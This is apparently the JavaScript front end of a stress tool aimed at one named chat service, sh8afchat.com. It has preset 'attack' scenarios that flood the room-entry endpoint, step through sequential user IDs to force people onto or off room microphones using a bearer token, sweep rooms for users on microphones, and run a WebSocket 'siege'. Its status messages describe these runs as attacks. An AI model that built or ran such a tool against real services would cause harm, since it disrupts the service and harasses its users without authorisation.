let allEndpoints = [];
const STORAGE_KEY = 'sh8af_load_tester_settings';

function saveSettings() {
    const settings = {
        http: {
            url: document.getElementById('targetUrl').value,
            method: document.getElementById('method').value,
            headers: document.getElementById('headers').value,
            body: document.getElementById('body').value,
            connections: document.getElementById('connections').value,
            duration: document.getElementById('duration').value,
            seqEnabled: document.getElementById('seqEnabled').checked,
            seqVar: document.getElementById('seqVar').value,
            seqStart: document.getElementById('seqStart').value,
            seqStep: document.getElementById('seqStep').value
        },
        ws: {
            url: document.getElementById('wsUrl').value,
            channels: document.getElementById('wsChannels').value,
            count: document.getElementById('wsCount').value,
            duration: document.getElementById('wsDuration').value
        },
        scenario: {
            roomId: document.getElementById('targetRoomId').value,
            token: document.getElementById('targetAuthToken').value
        }
    };
    localStorage.setItem(STORAGE_KEY, JSON.stringify(settings));
}

function loadSettings() {
    const raw = localStorage.getItem(STORAGE_KEY);
    if (!raw) return;
    try {
        const s = JSON.parse(raw);
        if (s.http) {
            document.getElementById('targetUrl').value = s.http.url || '';
            document.getElementById('method').value = s.http.method || 'POST';
            document.getElementById('headers').value = s.http.headers || '';
            document.getElementById('body').value = s.http.body || '';
            document.getElementById('connections').value = s.http.connections || 50;
            document.getElementById('duration').value = s.http.duration || 10;
            document.getElementById('seqEnabled').checked = s.http.seqEnabled || false;
            document.getElementById('seqVar').value = s.http.seqVar || 'id';
            document.getElementById('seqStart').value = s.http.seqStart || 1000;
            document.getElementById('seqStep').value = s.http.seqStep || 1;
            if (s.http.seqEnabled) document.getElementById('seqSettings').style.display = 'grid';
        }
        if (s.ws) {
            document.getElementById('wsUrl').value = s.ws.url || '';
            document.getElementById('wsChannels').value = s.ws.channels || '';
            document.getElementById('wsCount').value = s.ws.count || 100;
            document.getElementById('wsDuration').value = s.ws.duration || 60;
        }
        if (s.scenario) {
            document.getElementById('targetRoomId').value = s.scenario.roomId || '792';
            document.getElementById('targetAuthToken').value = s.scenario.token || '';
        }
    } catch (e) {}
}

async function runMicSweep() {
    const roomId = document.getElementById('targetRoomId').value;
    const token = document.getElementById('targetAuthToken').value;
    const msg = document.getElementById('scenarioMsg');
    
    msg.innerText = `🔍 Identifying users on microphones in Room ${roomId}...`;
    msg.style.color = '#f59e0b';

    try {
        const response = await fetch('/api/room-sweep', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ roomId, token })
        });
        const result = await response.json();
        
        if (result.status === 'success') {
            msg.innerText = `✅ Success: ${result.message}`;
            msg.style.color = '#10b981';
        } else {
            msg.innerText = `❌ Error: ${result.error}`;
            msg.style.color = '#ef4444';
        }
    } catch (e) {
        msg.innerText = `❌ Failed to connect to server: ${e.message}`;
        msg.style.color = '#ef4444';
    }
}
window.runMicSweep = runMicSweep;

async function executeScenario(type) {
    const roomId = document.getElementById('targetRoomId').value;
    const token = document.getElementById('targetAuthToken').value;
    const msg = document.getElementById('scenarioMsg');
    
    msg.innerText = `Preparing ${type} attack...`;
    
    // Auto-fill HTTP settings
    if (type === 'enter') {
        document.getElementById('targetUrl').value = 'https://sh8afchat.com/api/rooms/enter_room';
        document.getElementById('headers').value = JSON.stringify({
            "accept": "application/json",
            "authorization": `Bearer ${token}`,
            "content-type": "application/json",
            "x-app-code": Date.now().toString(),
            "x-app-version": "14"
        }, null, 2);
        document.getElementById('body').value = JSON.stringify({ "room_pass": "", "owner_id": roomId }, null, 2);
        document.getElementById('seqEnabled').checked = false;
        document.getElementById('seqSettings').style.display = 'none';
        document.getElementById('connections').value = 100;
    } else if (type === 'climb') {
        // Up Microphone using query params
        document.getElementById('targetUrl').value = `https://sh8afchat.com/api/rooms/up-microphone?owner_id=${roomId}&user_id={{id}}&position=0&is_swap=false`;
        document.getElementById('headers').value = JSON.stringify({
            "accept": "application/json",
            "authorization": `Bearer ${token}`,
            "content-type": "application/json",
            "x-app-code": Date.now().toString(),
            "x-app-version": "14"
        }, null, 2);
        document.getElementById('body').value = "{}";
        document.getElementById('seqEnabled').checked = true;
        document.getElementById('seqSettings').style.display = 'grid';
        document.getElementById('seqVar').value = 'id';
        document.getElementById('seqStart').value = 7000; // Example start
        document.getElementById('connections').value = 50;
    } else {
        document.getElementById('targetUrl').value = 'https://sh8afchat.com/api/rooms/leave-microphone';
        document.getElementById('headers').value = JSON.stringify({ "accept": "application/json", "authorization": `Bearer ${token}`, "content-type": "application/json" }, null, 2);
        document.getElementById('body').value = JSON.stringify({ "owner_id": roomId, "user_id": "{{id}}" }, null, 2);
        document.getElementById('seqEnabled').checked = true;
        document.getElementById('seqSettings').style.display = 'grid';
        document.getElementById('seqVar').value = 'id';
        document.getElementById('seqStart').value = 1;
        document.getElementById('connections').value = 20;
    }

    saveSettings();
    msg.innerText = `Launching attack on room ${roomId}... Redirecting to report.`;
    
    // Switch to HTTP Tab and trigger run
    const tabBtn = document.querySelector('.tab-btn[data-tab="httpTab"]');
    showTab('httpTab', tabBtn);
    
    setTimeout(() => {
        document.getElementById('runBtn').click();
    }, 500);
}

window.executeScenario = executeScenario;

function showTab(tabId, targetBtn) {
    document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
    document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
    document.getElementById(tabId).classList.add('active');
    if (targetBtn) targetBtn.classList.add('active');
}

document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.addEventListener('click', () => showTab(btn.dataset.tab, btn));
});

// HTTP Stress Logic
document.getElementById('runBtn').addEventListener('click', async () => {
    const runBtn = document.getElementById('runBtn');
    const resultsContent = document.getElementById('resultsContent');
    const noResults = document.getElementById('noResults');
    const rawDataBox = document.getElementById('rawData');
    
    saveSettings();
    let headers, body;
    try {
        headers = JSON.parse(document.getElementById('headers').value || '{}');
        body = JSON.parse(document.getElementById('body').value || '{}');
    } catch (e) { alert("Invalid JSON"); return; }

    const config = {
        url: document.getElementById('targetUrl').value,
        method: document.getElementById('method').value,
        headers: headers,
        body: body,
        connections: parseInt(document.getElementById('connections').value),
        duration: parseInt(document.getElementById('duration').value),
        sequencer: {
            enabled: document.getElementById('seqEnabled').checked,
            variable: document.getElementById('seqVar').value,
            start: parseInt(document.getElementById('seqStart').value),
            step: parseInt(document.getElementById('seqStep').value)
        }
    };

    runBtn.disabled = true;
    runBtn.innerText = '🔥 ATTACKING...';
    noResults.style.display = 'none';
    resultsContent.style.display = 'flex';
    rawDataBox.innerText = 'Engine ignition...';

    try {
        const response = await fetch('/api/test', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(config)
        });
        const result = await response.json();
        document.getElementById('resRequestsSec').innerText = Math.round(result.requests.average || 0);
        document.getElementById('resLatency').innerText = (result.latency.average || 0).toFixed(2) + ' ms';
        const rate = result.requests.total > 0 ? ((result['2xx'] / result.requests.total) * 100).toFixed(1) : '0';
        document.getElementById('resSuccess').innerText = rate + '%';
        rawDataBox.innerText = JSON.stringify(result, null, 2);
    } catch (error) {
        rawDataBox.innerText = 'Error: ' + error.message;
    } finally {
        runBtn.disabled = false;
        runBtn.innerText = 'Launch HTTP Test ⚡';
    }
});

// Endpoint Library
async function loadEndpoints() {
    try {
        const response = await fetch('endpoints.json');
        allEndpoints = await response.json();
        const listEl = document.getElementById('endpointList');
        listEl.innerHTML = '';
        allEndpoints.forEach((ep) => {
            const div = document.createElement('div');
            div.className = 'endpoint-item';
            div.innerHTML = `<div><span class="method method-${ep.method}">${ep.method}</span><span class="name">${ep.name}</span></div><div class="url">${ep.url}</div>`;
            div.onclick = () => {
                document.getElementById('targetUrl').value = ep.url;
                document.getElementById('method').value = ep.method;
                document.getElementById('headers').value = JSON.stringify(ep.headers, null, 2);
                document.getElementById('body').value = ep.body ? JSON.stringify(ep.body, null, 2) : '{}';
                saveSettings();
            };
            listEl.appendChild(div);
        });
    } catch (e) {}
}

document.getElementById('endpointSearch').addEventListener('input', (e) => {
    const term = e.target.value.toLowerCase();
    const items = document.querySelectorAll('.endpoint-item');
    items.forEach(item => {
        const text = item.innerText.toLowerCase();
        item.style.display = text.includes(term) ? 'block' : 'none';
    });
});

document.getElementById('seqEnabled').addEventListener('change', (e) => {
    document.getElementById('seqSettings').style.display = e.target.checked ? 'grid' : 'none';
    saveSettings();
});

// WS Siege Logic
document.getElementById('runWsBtn').addEventListener('click', async () => {
    saveSettings();
    const btn = document.getElementById('runWsBtn');
    const url = document.getElementById('wsUrl').value;
    const count = parseInt(document.getElementById('wsCount').value);
    const duration = parseInt(document.getElementById('wsDuration').value);
    const channels = document.getElementById('wsChannels').value.split('\n').filter(l => l.trim());
    btn.disabled = true;
    document.getElementById('wsStatus').innerText = 'Siege Active';
    try {
        await fetch('/api/socket-test', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ url, count, channels, duration })
        });
        setTimeout(() => {
            document.getElementById('wsStatus').innerText = 'Complete';
            btn.disabled = false;
        }, duration * 1000);
    } catch (e) { btn.disabled = false; }
});

function clearSavedSettings() { localStorage.removeItem(STORAGE_KEY); location.reload(); }
window.clearSavedSettings = clearSavedSettings;

loadEndpoints();
loadSettings();
